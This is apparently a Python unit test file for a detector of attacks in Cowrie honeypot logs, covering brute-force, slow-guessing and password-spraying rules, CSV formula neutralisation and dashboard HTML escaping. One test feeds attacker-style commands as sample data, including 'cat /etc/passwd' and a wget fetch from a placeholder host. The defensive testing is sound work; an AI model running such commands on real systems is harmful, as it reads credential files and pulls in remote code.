import json, unittest
from detect import load, detect, dashboard, safe_cell


def line(eventid, second, **extra):
    return json.dumps({"eventid": eventid, "timestamp": f"2027-01-01T10:{second // 60:02}:{second % 60:02}Z",
                       "session": "s1", "src_ip": "10.0.0.5", **extra})


def rules(lines):
    return {a["rule"] for a in detect(load(lines))}


class Rules(unittest.TestCase):
    def test_brute_force_then_success(self):
        lines = [line("cowrie.login.failed", i, password="x") for i in range(5)]
        lines.append(line("cowrie.login.success", 6, password="y"))
        self.assertEqual(rules(lines), {"R1", "R2"})

    def test_one_typo_is_quiet(self):
        self.assertEqual(rules([line("cowrie.login.failed", 1, password="x"),
                                line("cowrie.login.success", 5, password="y")]), set())

    def test_slow_guessing(self):
        lines = [line("cowrie.login.failed", i * 120, password="x") for i in range(5)]
        self.assertEqual(rules(lines), {"R5"})

    def test_same_password_many_sources(self):
        lines = [line("cowrie.login.failed", i, password="x", src_ip=f"10.0.0.{i}") for i in range(3)]
        self.assertEqual(rules(lines), {"R6"})

    def test_custom_threshold(self):
        lines = [line("cowrie.login.failed", i, password="x") for i in range(2)]
        found = detect(load(lines), {"fast_failures": 2})
        self.assertEqual([a["rule"] for a in found], ["R1"])

    def test_csv_formula_is_neutralised(self):
        self.assertEqual(safe_cell("=1+1"), "'=1+1")
        self.assertEqual(safe_cell("whoami"), "whoami")

    def test_commands(self):
        cmds = ["whoami", "uname -a", "cat /etc/passwd", "wget http://192.0.2.1/a"]
        lines = [line("cowrie.command.input", i, input=c) for i, c in enumerate(cmds)]
        self.assertEqual(rules(lines), {"R3", "R4"})

    def test_bad_lines_and_escaping(self):
        self.assertEqual(load(["not json", "[]"]), [])
        self.assertIn("&lt;script&gt;", dashboard({}, [("<script>", 1)], []))


if __name__ == "__main__":
    unittest.main()
